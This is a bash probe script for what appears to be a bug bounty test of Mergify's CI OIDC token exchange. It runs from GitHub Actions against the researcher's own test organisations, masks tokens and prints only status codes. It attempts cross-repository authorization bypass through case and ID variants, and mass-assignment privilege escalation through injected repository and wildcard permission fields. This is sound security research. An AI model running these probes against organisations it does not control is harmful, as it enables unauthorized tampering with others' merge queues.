#!/usr/bin/env bash
# Sonda del OIDC exchange de Mergify (bug bounty H1, orgs propias h1lab-mrg-*).
# Enmascara el ID token y el token de Mergify; imprime solo status, error_code y claims no secretos.
# Uso: probe.sh <modo>   modo = exchange | full
set -u
MODE="${1:-exchange}"
API="https://api.mergify.com/v1"
O="h1lab-mrg-a"; R="mq-test-a"; OID=364911266; RID=1483734123
UA="h1-research (HackerOne)"

idt=$(curl -sS -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=https://api.mergify.com" | jq -r .value)
echo "::add-mask::$idt"

b64url() { local s="$1"; s="${s//-/+}"; s="${s//_//}"; while (( ${#s} % 4 )); do s="$s="; done; echo "$s" | base64 -d 2>/dev/null; }
echo "CLAIMS $(b64url "$(echo "$idt" | cut -d. -f2)" | jq -c '{sub,repository,repository_id,repository_owner,repository_visibility,environment,event_name,ref,workflow_ref,job_workflow_ref}')"

# exchange <etiqueta> <body-json> -> deja el token en $TOK (o vacío)
exchange() {
  local label="$1" body="$2" code
  code=$(curl -sS -o /tmp/ex.json -w '%{http_code}' -A "$UA" -X POST "$API/ci/oidc/exchange" \
    -H 'content-type: application/json' --data-binary "$body")
  TOK=""
  if [ "$code" = "200" ]; then
    TOK=$(jq -r .token /tmp/ex.json); echo "::add-mask::$TOK"
    echo "EXCHANGE [$label] 200 expires_in=$(jq -r .expires_in /tmp/ex.json)"
  else
    echo "EXCHANGE [$label] $code $(jq -c '{error_code,detail}' /tmp/ex.json 2>/dev/null || head -c 200 /tmp/ex.json)"
  fi
  rm -f /tmp/ex.json
  sleep 1
}

# call <método> <path> -> status + error_code (sin cuerpo con datos)
call() {
  local m="$1" p="$2" code
  code=$(curl -sS -o /tmp/c.json -w '%{http_code}' -A "$UA" -X "$m" "$API$p" -H "Authorization: Bearer $TOK" -H 'content-type: application/json')
  echo "CALL $m $p -> $code $(jq -c '.error_code // (.detail|tostring|.[0:90]) // empty' /tmp/c.json 2>/dev/null)"
  rm -f /tmp/c.json
  sleep 1
}

body=$(jq -nc --arg t "$idt" '{id_token:$t}')
exchange "base" "$body"

if [ "$MODE" = "full" ] && [ -n "$TOK" ]; then
  # O3: alcance por repo. DELETE pause sobre una queue no pausada: authz OK -> 404/204; rechazo -> 403 CI_TOKEN_REFUSED
  call GET    "/application"
  call DELETE "/repos/$O/$R/merge-queue/pause"
  call DELETE "/repos/h1lab-mrg-b/mq-test-b/merge-queue/pause"
  call DELETE "/repos/H1LAB-MRG-A/MQ-TEST-A/merge-queue/pause"
  call DELETE "/repos/h1lab-mrg-b/$R/merge-queue/pause"
  call DELETE "/repos/$OID/$R/merge-queue/pause"
  call DELETE "/repos/$O/$RID/merge-queue/pause"
  call GET    "/repos/$O/$R/merge-queue/status"
  call GET    "/ci/$O/oidc/trust-policies"
  call GET    "/ci/$O/oidc/exchanges?repository_id=$RID"

  # O4: mass assignment en el exchange
  for extra in '{repository:"h1lab-mrg-b/mq-test-b",repository_id:1483734217,owner:"h1lab-mrg-b"}' \
               '{permissions:{"*":"write"}}' \
               '{repository:"h1lab-mrg-a/mq-test-a",permissions:{merge_queue:"read"}}'; do
    b=$(jq -nc --arg t "$idt" "{id_token:\$t} + $extra")
    exchange "extra $extra" "$b"
    if [ -n "$TOK" ]; then
      call DELETE "/repos/h1lab-mrg-b/mq-test-b/merge-queue/pause"
      call GET    "/repos/$O/$R/merge-queue/status"
    fi
  done
fi
echo "FIN"
